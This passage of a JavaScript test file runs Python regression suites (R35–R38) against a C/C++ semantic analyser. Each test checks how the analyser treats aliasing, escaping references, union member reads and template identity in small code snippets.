s8_in0  = "union U { int v; int b; };\\nstatic const U C{1};\\nvoid note(int);\\nint ok(int x){ return x == 0; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r35_m8_inactive_union_member_read_refused"] = (
    is_cred(cm(s8_act, "d == C.v")["claim_results"][1])
    and is_ref(cm(s8_in1, "d == C.b")["claim_results"][1])
    and is_ref(cm(s8_in0, "d == C.b")["claim_results"][1])
)

# M9: Post-sink escape int &r = d; (no loop) does NOT cause earlier ext() to invalidate d!
s9_post = "void ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; ext(); note(d); int &r = d; (void)r; }\\n"
s9_pre  = "void ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ int &r = d; (void)r; if(!ok(d))return; ext(); note(d); }\\n"
res["r35_m9_post_sink_escape_position_sensitive"] = (
    is_cred(cm(s9_post, "d == 1")["claim_results"][1])
    and is_abs(cm(s9_pre, "d == 1")["claim_results"][1])
)

# M10: By-value parameter C<int&> s is a genuine automatic local (not a reference param!), survives ext()!
s10_t = "template<class T> struct C { int a; };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(C<int&> s){ if(!ok(s.a))return; ext(); note(s.a); }\\n"
res["r35_m10_ref_template_arg_is_by_value_local"] = is_cred(
    cm(s10_t, "s.a == 1", sink="note(s.a);")["claim_results"][1]
)

# L1: Fully-initialized record array B a[1] = {{0}} ignores unused overflowing default member initializer of B::x!
s11_full = "struct B { int x = ((2147483647 + 1) < 0); };\\nstruct S { B a[1]; int v; };\\nstatic const S C{{{0}}, 1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s11_part = "struct B { int x = ((2147483647 + 1) < 0); };\\nstruct S { B a[2]; int v; };\\nstatic const S C{{{0}}, 1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r35_l1_fully_initialized_record_array_credited"] = (
    is_cred(cm(s11_full, "d == C.v")["claim_results"][1])
    and is_ref(cm(s11_part, "d == C.v")["claim_results"][1])
)

print(json.dumps(res))
`));
  const expectedR35Keys = [
    "r35_m1_caller_partial_array_filler_write",
    "r35_m2_lambda_ref_capture_escape",
    "r35_m3_bidirectional_ref_alias_write",
    "r35_m4_reinterpret_cast_invalidates_whole_root",
    "r35_m5_const_method_self_alias_ptr_deref",
    "r35_m6_template_arg_cv_preserved",
    "r35_m7_pointee_const_vs_pointer_const_ref",
    "r35_m8_inactive_union_member_read_refused",
    "r35_m9_post_sink_escape_position_sensitive",
    "r35_m10_ref_template_arg_is_by_value_local",
    "r35_l1_fully_initialized_record_array_credited",
  ];
  for (const k of expectedR35Keys) {
    assert.equal(out[k], true, `R35 regression failed: ${k}`);
  }
});

test("Phase 18 Review R36 regression suite: lambda init-capture writes, const ref-field methods, ctor self-aliases, char template args, union paths & C/CIS, per-call escape cutoff, distinct escaped locals, and 2D record arrays", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r): return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"
def is_abs(r):  return r["passed"] is True and r["matched_by"] == "none"
def is_ref(r):  return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

res = {}

# M1: Lambda init-capture write [&z = (d = 9)] executes at lambda creation; [&z = (e = 9)] preserves d!
s1_mut = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; auto fn = [&z = (d = 9)](){}; (void)fn; note(d); }\\n"
s1_ok  = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; auto fn = [&z = (e = 9)](){}; (void)fn; note(d); }\\n"
res["r36_m1_lambda_init_capture_write_executed"] = (
    is_abs(cm(s1_mut, "d == 1")["claim_results"][1])
    and is_cred(cm(s1_ok, "d == 1")["claim_results"][1])
)

# M2: const method writing through reference field r = 9 invalidates s.a; empty const method on plain S preserves!
s2_mut = "struct S { int a; int &r; S():a(1),r(a){} void set() const { r = 9; } };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s; if(!ok(s.a))return; s.set(); note(s.a); }\\n"
s2_ok  = "struct S { int a; S():a(1){} void noop() const {} };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s; if(!ok(s.a))return; s.noop(); note(s.a); }\\n"
res["r36_m2_const_method_ref_field_mutation"] = (
    is_abs(cm(s2_mut, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s2_ok, "s.a == 1", sink="note(s.a);")["claim_results"][1])
)

# M3: Caller-side writes through ctor-established self-aliases (*s.p = 9, s.r = 9 -> s.a, s.a = 9 -> s.r) with NO method call!
s3_ptr = "struct S { int a; int *p; S():a(1),p(&a){} };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s; if(!ok(s.a))return; *s.p = 9; note(s.a); }\\n"
s3_r2a = "struct S { int a; int &r; S():a(1),r(a){} };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s; if(!ok(s.a))return; s.r = 9; note(s.a); }\\n"
s3_a2r = "struct S { int a; int &r; S():a(1),r(a){} };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s; if(!ok(s.r))return; s.a = 9; note(s.r); }\\n"
s3_ok  = "struct S { int a; int &r; S():a(1),r(a){} };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int e){ S s; if(!ok(s.r))return; e = 9; note(s.r); }\\n"
res["r36_m3_ctor_self_alias_caller_writes"] = (
    is_abs(cm(s3_ptr, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_abs(cm(s3_r2a, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_abs(cm(s3_a2r, "s.r == 1", sink="note(s.r);")["claim_results"][1])
    and is_cred(cm(s3_ok, "s.r == 1", sink="note(s.r);")["claim_results"][1])
)

# M4: Character template arg C<'<'> &s is a REAL reference param (invalidated by ext()); C<'<'> s by-value survives!
s4_ref = "template<char K> struct C { int a; };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(C<'<'> &s){ if(!ok(s.a))return; ext(); note(s.a); }\\n"
s4_val = "template<char K> struct C { int a; };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(C<'<'> s){ if(!ok(s.a))return; ext(); note(s.a); }\\n"
res["r36_m4_char_template_arg_ref_param"] = (
    is_abs(cm(s4_ref, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s4_val, "s.a == 1", sink="note(s.a);")["claim_results"][1])
)

# M5: Inactive C++ union reads via (&C)->b and C[0].b refused; active (&C)->a and C[0].a credited!
s5_ptr = "union U { int a; int b; };\\nstatic const U C{1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s5_arr = "union U { int a; int b; };\\nstatic const U C[1] = {{1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r36_m5_cpp_union_arrow_and_array_paths"] = (
    is_ref(cm(s5_ptr, "d == (&C)->b")["claim_results"][1])
    and is_cred(cm(s5_ptr, "d == (&C)->a")["claim_results"][1])
    and is_ref(cm(s5_arr, "d == C[0].b")["claim_results"][1])
    and is_cred(cm(s5_arr, "d == C[0].a")["claim_results"][1])
)

# M6: Later escape int &r = d; after ext() does NOT invalidate earlier ext(); write/call AFTER r DOES!
s6_ok   = "void ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; ext(); int &r = d; (void)r; note(d); }\\n"
s6_mut  = "void ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; int &r = d; (void)r; ext(); note(d); }\\n"
s6_mut2 = "void ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; ext(); int &r = d; r = 9; note(d); }\\n"
res["r36_m6_per_call_escape_cutoff"] = (
    is_cred(cm(s6_ok, "d == 1")["claim_results"][1])
    and is_abs(cm(s6_mut, "d == 1")["claim_results"][1])
    and is_abs(cm(s6_mut2, "d == 1")["claim_results"][1])
)

# M7: Two distinct escaped locals (int &r = d; int &t = e; guard d; e = 9;) NEVER alias each other!
s7_ok  = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ int &r = d; int &t = e; (void)r; (void)t; if(!ok(d))return; e = 9; note(d); }\\n"
s7_mut = "void note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ int &r = d; int &t = e; (void)r; (void)t; if(!ok(d))return; t = 9; note(d); }\\n"
res["r36_m7_distinct_escaped_locals_no_false_alias"] = (
    is_cred(cm(s7_ok, "d == 1")["claim_results"][1])
    and is_abs(cm(s7_mut, "d == 1")["claim_results"][1])
)

# L1: Valid union reads credited: (a) C type-punning C.b, (b) C++ standard-layout common initial sequence C.b.x (while non-CIS C.b.y refused)!
s8_c   = "union U { int a; int b; };\\nstatic const union U C = {1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s8_cis = "struct A { int x; double z; };\\nstruct B { int x; int y; };\\nunion U { A a; B b; };\\nstatic const U C{{1, 0.0}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r36_l1_valid_c_and_cpp_cis_union_reads"] = (
    is_cred(cm(s8_c, "d == C.b", lang="c")["claim_results"][1])
    and is_cred(cm(s8_cis, "d == C.b.x")["claim_results"][1])
    and is_ref(cm(s8_cis, "d == C.b.y")["claim_results"][1])
)

# L2: Fully explicit 2D record array B a[1][1] = {{{0}}} credited; partial B a[1][2] = {{{0}}} refused!
s9_2d_ok  = "struct B { int x = ((2147483647 + 1) < 0); };\\nstruct S { B a[1][1]; int v; };\\nstatic const S C{{{{0}}}, 1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s9_2d_bad = "struct B { int x = ((2147483647 + 1) < 0); };\\nstruct S { B a[1][2]; int v; };\\nstatic const S C{{{{0}}}, 1};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r36_l2_2d_fully_explicit_record_array"] = (
    is_cred(cm(s9_2d_ok, "d == C.v")["claim_results"][1])
    and is_ref(cm(s9_2d_bad, "d == C.v")["claim_results"][1])
)

print(json.dumps(res))
`));
  const expectedR36Keys = [
    "r36_m1_lambda_init_capture_write_executed",
    "r36_m2_const_method_ref_field_mutation",
    "r36_m3_ctor_self_alias_caller_writes",
    "r36_m4_char_template_arg_ref_param",
    "r36_m5_cpp_union_arrow_and_array_paths",
    "r36_m6_per_call_escape_cutoff",
    "r36_m7_distinct_escaped_locals_no_false_alias",
    "r36_l1_valid_c_and_cpp_cis_union_reads",
    "r36_l2_2d_fully_explicit_record_array",
  ];
  for (const k of expectedR36Keys) {
    assert.equal(out[k], true, `R36 regression failed: ${k}`);
  }
});

test("Phase 18 Review R37 regression suite: ctor templates, nested ctor escape, arg-eval escape cutoff, partial union array_filler, union ctor init, nested CIS & pointee CV & bit-fields, lazy union index 64 & 3D budget, and template<auto> identity", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r): return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"
def is_abs(r):  return r["passed"] is True and r["matched_by"] == "none"
def is_ref(r):  return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

res = {}

# M1: Constructor template under FunctionTemplateDecl storing &a in p invalidates *s.p = 9; safe ctor template preserves!
s1_mut = "struct S { int a; int *p; template<class T> S(T):a(1),p(&a){} };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s(0); if(!ok(s.a))return; *s.p = 9; note(s.a); }\\n"
s1_ok  = "struct S { int a; int b; template<class T> S(T):a(1),b(2){} };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s(0); if(!ok(s.a))return; ext(); note(s.a); }\\n"
res["r37_m1_ctor_template_self_escape"] = (
    is_abs(cm(s1_mut, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s1_ok, "s.a == 1", sink="note(s.a);")["claim_results"][1])
)

# M2: Local CXXConstructExpr X(a) inside ordinary constructor publishes &a globally; paired non-escaping ctor preserves!
s2_mut = "int *gp;\\nstruct X { X(int &r){ gp = &r; } };\\nstruct S { int a; S():a(1){ X x(a); (void)x; } };\\nvoid ext(){ *gp = 9; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s; if(!ok(s.a))return; ext(); note(s.a); }\\n"
s2_ok  = "struct S { int a; S():a(1){} };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(){ S s; if(!ok(s.a))return; ext(); note(s.a); }\\n"
res["r37_m2_nested_ctor_publishes_member_ref"] = (
    is_abs(cm(s2_mut, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s2_ok, "s.a == 1", sink="note(s.a);")["claim_results"][1])
)

# M3: Argument/operand evaluation escape ext((p = &d, 0)) AND *p = (p = &d, 9) invalidate d; &e preserves d!
s3_mut  = "int *p;\\nvoid ext(int){ *p = 9; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; ext((p = &d, 0)); note(d); }\\n"
s3_ok   = "int *p;\\nvoid ext(int){ *p = 9; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; ext((p = &e, 0)); note(d); }\\n"
s3_wmut = "int *p;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; *p = (p = &d, 9); note(d); }\\n"
s3_wok  = "int *p;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d, int e){ if(!ok(d))return; *p = (p = &e, 9); note(d); }\\n"
res["r37_m3_call_arg_escape_cutoff"] = (
    is_abs(cm(s3_mut, "d == 1")["claim_results"][1])
    and is_cred(cm(s3_ok, "d == 1")["claim_results"][1])
    and is_abs(cm(s3_wmut, "d == 1")["claim_results"][1])
    and is_cred(cm(s3_wok, "d == 1")["claim_results"][1])
)

# M4: Partial union array {{1}} activates C[0].a and filler C[1].b!
s4_arr = "union U { int a; int b = 1; };\\nstatic const U C[2] = {{1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r37_m4_partial_union_array_filler_order"] = (
    is_cred(cm(s4_arr, "d == C[0].a")["claim_results"][1])
    and is_ref(cm(s4_arr, "d == C[0].b")["claim_results"][1])
    and is_cred(cm(s4_arr, "d == C[1].b")["claim_results"][1])
    and is_ref(cm(s4_arr, "d == C[1].a")["claim_results"][1])
)

# M5: Union explicit ctor initializer U():b(1){} overrides unused in-class default a=1!
s5_ctor = "union U { int a = 1; int b; constexpr U() : b(1) {} };\\nstatic const U C;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r37_m5_union_ctor_init_overrides_default"] = (
    is_cred(cm(s5_ctor, "d == C.b")["claim_results"][1])
    and is_ref(cm(s5_ctor, "d == C.a")["claim_results"][1])
)

# M6: Nested CIS requires enclosing field layout compatibility ({int v; int z;} vs {int v; char z;} REFUSED)!
s6_bad = "struct I1 { int v; int z; };\\nstruct I2 { int v; char z; };\\nstruct A { I1 i; };\\nstruct B { I2 i; };\\nunion U { A a; B b; };\\nstatic const U C{{{1, 2}}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s6_ok  = "struct I1 { int v; int z; };\\nstruct I2 { int v; int z; };\\nstruct A { I1 i; };\\nstruct B { I2 i; };\\nunion U { A a; B b; };\\nstatic const U C{{{1, 2}}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r37_m6_nested_cis_enclosing_compat"] = (
    is_ref(cm(s6_bad, "d == C.b.i.v")["claim_results"][1])
    and is_cred(cm(s6_ok, "d == C.b.i.v")["claim_results"][1])
)

# M7: Layout compatibility preserves pointee const (int* vs const int* REFUSED; int* vs int* CREDITED)!
s7_bad = "struct A { int *p; int v; };\\nstruct B { const int *p; int v; };\\nunion U { A a; B b; };\\nstatic const U C{{0, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s7_ok  = "struct A { int *p; int v; };\\nstruct B { int *p; int v; };\\nunion U { A a; B b; };\\nstatic const U C{{0, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r37_m7_cis_preserves_pointee_qualifiers"] = (
    is_ref(cm(s7_bad, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s7_ok, "d == C.b.v")["claim_results"][1])
)

# M8 & L1: Lazy union resolution handles index 64 cleanly AND ignores huge unused 3D union arrays!
init65 = ",".join(["{1}"] * 65)
s8_65 = f"union U {{ int a; int b; }};\\nstatic const U UNUSED[32][32][32] = {{{{{{{{1}}}}}}}};\\nstatic const U C[65] = {{{init65}}};\\nvoid note(int);\\nint ok(int x){{ return x == 1; }}\\nvoid f(int d){{ if(!ok(d))return; note(d); }}\\n"
res["r37_m8_l1_lazy_union_index64_and_unused_3d"] = (
    is_cred(cm(s8_65, "d == C[64].a")["claim_results"][1])
    and is_ref(cm(s8_65, "d == C[64].b")["claim_results"][1])
)

# L2: Deduced template<auto K> preserves C<true> and C<'<'> specialization identity!
s9_t = "template<auto K> struct C { int a; };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(C<true> s){ if(!ok(s.a))return; ext(); note(s.a); }\\n"
s9_c = "template<auto K> struct C { int a; };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(C<'<'> s){ if(!ok(s.a))return; ext(); note(s.a); }\\n"
res["r37_l2_auto_template_bool_and_char_identity"] = (
    is_cred(cm(s9_t, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s9_c, "s.a == 1", sink="note(s.a);")["claim_results"][1])
)

# L3: Equal-width unsigned int bit-fields participate in CIS; unequal widths do NOT!
s10_eq = "struct A { unsigned int f : 1; int v; };\\nstruct B { unsigned int f : 1; int v; };\\nunion U { A a; B b; };\\nstatic const U C{{0, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s10_ne = "struct A { unsigned int f : 1; int v; };\\nstruct B { unsigned int f : 2; int v; };\\nunion U { A a; B b; };\\nstatic const U C{{0, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r37_l3_equal_width_bitfields_in_cis"] = (
    is_cred(cm(s10_eq, "d == C.b.v")["claim_results"][1])
    and is_ref(cm(s10_ne, "d == C.b.v")["claim_results"][1])
)

print(json.dumps(res))
`));
  const expectedR37Keys = [
    "r37_m1_ctor_template_self_escape",
    "r37_m2_nested_ctor_publishes_member_ref",
    "r37_m3_call_arg_escape_cutoff",
    "r37_m4_partial_union_array_filler_order",
    "r37_m5_union_ctor_init_overrides_default",
    "r37_m6_nested_cis_enclosing_compat",
    "r37_m7_cis_preserves_pointee_qualifiers",
    "r37_m8_l1_lazy_union_index64_and_unused_3d",
    "r37_l2_auto_template_bool_and_char_identity",
    "r37_l3_equal_width_bitfields_in_cis",
  ];
  for (const k of expectedR37Keys) {
    assert.equal(out[k], true, `R37 regression failed: ${k}`);
  }
});

test("Phase 18 Review R38 regression suite: CIS in-class init crash, implicit struct default-init union, unnamed bit-field aggr index, array bounds in CIS, packed/alignas attrs, explicit auto spec collision + suffixes/3-bools, C++17 AST sequencing (+ vs ,), budgeted memoized CIS, alignof bit-field width, and struct CXXDefaultInitExpr", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

def cm(src, needle, lang="cpp", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

def is_cred(r): return r["passed"] is False and r["matched_by"] == "interprocedural_inlined_helper_guard"
def is_abs(r):  return r["passed"] is True and r["matched_by"] == "none"
def is_ref(r):  return r["passed"] is False and r["matched_by"] == "incomplete_guard_probe_refused"

res = {}

# M1: One field with in-class initializer vs plain field in CIS must NOT raise TypeError!
s1_m1 = "struct A { int x = 1; int v; };\\nstruct B { int x; int v; };\\nunion U { A a; B b; };\\nstatic const U C{{1, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r38_m1_cis_inclass_init_no_crash"] = is_cred(cm(s1_m1, "d == C.b.v")["claim_results"][1])

# M2: Default-constructed enclosing struct S{ U u; } where U's 2nd member has default init activates u.b, refuses u.a!
s2_m2 = "union U { int a; int b = 1; };\\nstruct S { U u; };\\nstatic const S C;\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r38_m2_implicit_struct_default_init_union_member"] = (
    is_cred(cm(s2_m2, "d == C.u.b")["claim_results"][1])
    and is_ref(cm(s2_m2, "d == C.u.a")["claim_results"][1])
)

# M3: Unnamed zero-width bit-field before two unions does NOT shift aggregate InitListExpr slots!
s3_m3 = "union U { int a; int b; };\\nstruct S { int : 0; U u1; U u2; };\\nstatic const S C = {{1}, {.b = 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r38_m3_unnamed_bitfield_aggr_init_alignment"] = (
    is_cred(cm(s3_m3, "d == C.u1.a")["claim_results"][1])
    and is_ref(cm(s3_m3, "d == C.u1.b")["claim_results"][1])
    and is_cred(cm(s3_m3, "d == C.u2.b")["claim_results"][1])
    and is_ref(cm(s3_m3, "d == C.u2.a")["claim_results"][1])
)

# M4: Array bounds preserved in CIS (I[2] vs I[1] REFUSED; I[2] vs I[2] CREDITED)!
s4_bad = "struct I { int k; };\\nstruct A { I arr[2]; int v; };\\nstruct B { I arr[1]; int v; };\\nunion U { A a; B b; };\\nstatic const U C{{{{0},{0}}, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s4_ok  = "struct I { int k; };\\nstruct A { I arr[2]; int v; };\\nstruct B { I arr[2]; int v; };\\nunion U { A a; B b; };\\nstatic const U C{{{{0},{0}}, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r38_m4_array_bounds_preserved_in_cis"] = (
    is_ref(cm(s4_bad, "d == C.b.v")["claim_results"][1])
    and is_cred(cm(s4_ok, "d == C.b.v")["claim_results"][1])
)

# M5: Packing / alignment attributes on record or nested record refused in CIS!
s5_pack = "struct __attribute__((packed)) A { char c; int v; };\\nstruct B { char c; int v; };\\nunion U { A a; B b; };\\nstatic const U C{{0, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
s5_algn = "struct alignas(16) I1 { int x; };\\nstruct I2 { int x; };\\nstruct A { I1 i; int v; };\\nstruct B { I2 i; int v; };\\nunion U { A a; B b; };\\nstatic const U C{{{0}, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r38_m5_record_packing_and_alignment_attrs_refused"] = (
    is_ref(cm(s5_pack, "d == C.b.v")["claim_results"][1])
    and is_ref(cm(s5_algn, "d == C.b.v")["claim_results"][1])
)

# M6: Explicit self-escaping template<> struct C<false> alongside plain C<0> MUST invalidate *s.p = 9 on C<false>!
s6_m6 = "template<auto K> struct C { int a; };\\ntemplate<> struct C<false> { int a; int *p; C():a(1),p(&a){} };\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid g(C<0> t){ (void)t; }\\nvoid f(){ C<false> s; if(!ok(s.a))return; *s.p = 9; note(s.a); }\\n"
res["r38_m6_explicit_auto_spec_collision_fail_closed"] = is_abs(
    cm(s6_m6, "s.a == 1", sink="note(s.a);")["claim_results"][1]
)

# M7: Unsequenced sibling operands of + (ext() + (p = &d, 0) AND (p = &d, 0) + ext()) BOTH invalidate;
# strictly left-to-right comma (ext(), (p = &d, 0)) preserves while ((p = &d, 0), ext()) invalidates!
s7_p1 = "int *p;\\nint ext(){ *p = 9; return 0; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; int t = ext() + (p = &d, 0); (void)t; note(d); }\\n"
s7_p2 = "int *p;\\nint ext(){ *p = 9; return 0; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; int t = (p = &d, 0) + ext(); (void)t; note(d); }\\n"
s7_c1 = "int *p;\\nint ext(){ return 0; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; int t = (ext(), (p = &d, 0)); (void)t; note(d); }\\n"
s7_c2 = "int *p;\\nint ext(){ *p = 9; return 0; }\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; int t = ((p = &d, 0), ext()); (void)t; note(d); }\\n"
res["r38_m7_cpp17_ast_sequencing_plus_vs_comma"] = (
    is_abs(cm(s7_p1, "d == 1")["claim_results"][1])
    and is_abs(cm(s7_p2, "d == 1")["claim_results"][1])
    and is_cred(cm(s7_c1, "d == 1")["claim_results"][1])
    and is_abs(cm(s7_c2, "d == 1")["claim_results"][1])
)

# M8: 10-level repeated nested layout DAG (2^10=1024 paths without memoization -> O(10) with memoization!)
# credits matching leaf types and refuses mismatched leaf types!
dag_ok = ["struct L0a { int x; }; struct L0b { int x; };"]
dag_bad = ["struct L0a { int x; }; struct L0b { char x; };"]
for _i in range(1, 11):
    _ln = f"struct L{_i}a {{ L{_i-1}a a; L{_i-1}a b; }}; struct L{_i}b {{ L{_i-1}b a; L{_i-1}b b; }};"
    dag_ok.append(_ln)
    dag_bad.append(_ln)
_dag_tail = [
    "struct A { L10a t; int v; }; struct B { L10b t; int v; };",
    "union U { A a; B b; };",
    "static const U C{{{}, 1}};",
    "void note(int);",
    "int ok(int x){ return x == 1; }",
    "void f(int d){ if(!ok(d))return; note(d); }",
]
s8_m8_ok  = "\\n".join(dag_ok + _dag_tail) + "\\n"
s8_m8_bad = "\\n".join(dag_bad + _dag_tail) + "\\n"
res["r38_m8_memoized_budgeted_cis_dag"] = (
    is_cred(cm(s8_m8_ok, "d == C.b.v")["claim_results"][1])
    and is_ref(cm(s8_m8_bad, "d == C.b.v")["claim_results"][1])
)

# L1: Unsigned/long suffixed literals AND 3-bool template<auto> specializations retain valid credit!
s9_u  = "template<auto K> struct C { int a; };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(C<1u> s){ if(!ok(s.a))return; ext(); note(s.a); }\\n"
s9_l  = "template<auto K> struct C { int a; };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(C<1L> s){ if(!ok(s.a))return; ext(); note(s.a); }\\n"
s9_b3 = "template<auto X, auto Y, auto Z> struct C3 { int a; };\\nvoid ext();\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(C3<true, false, true> s){ if(!ok(s.a))return; ext(); note(s.a); }\\n"
res["r38_l1_auto_template_suffixes_and_3bools"] = (
    is_cred(cm(s9_u, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s9_l, "s.a == 1", sink="note(s.a);")["claim_results"][1])
    and is_cred(cm(s9_b3, "s.a == 1", sink="note(s.a);")["claim_results"][1])
)

# L2: Equal bit-field width expressed as alignof(int) credited via Clang ConstantExpr.value!
s10_l2 = "struct A { unsigned int f : alignof(int); int v; };\\nstruct B { unsigned int f : alignof(int); int v; };\\nunion U { A a; B b; };\\nstatic const U C{{0, 1}};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r38_l2_alignof_bitfield_width_cis"] = is_cred(cm(s10_l2, "d == C.b.v")["claim_results"][1])

# L3: Struct aggregate with in-class union initializer (CXXDefaultInitExpr) credits active, refuses inactive!
s11_l3 = "union U { int a; int b; };\\nstruct S { U u = {1}; };\\nstatic const S C{};\\nvoid note(int);\\nint ok(int x){ return x == 1; }\\nvoid f(int d){ if(!ok(d))return; note(d); }\\n"
res["r38_l3_struct_inclass_union_default_init_expr"] = (
    is_cred(cm(s11_l3, "d == C.u.a")["claim_results"][1])
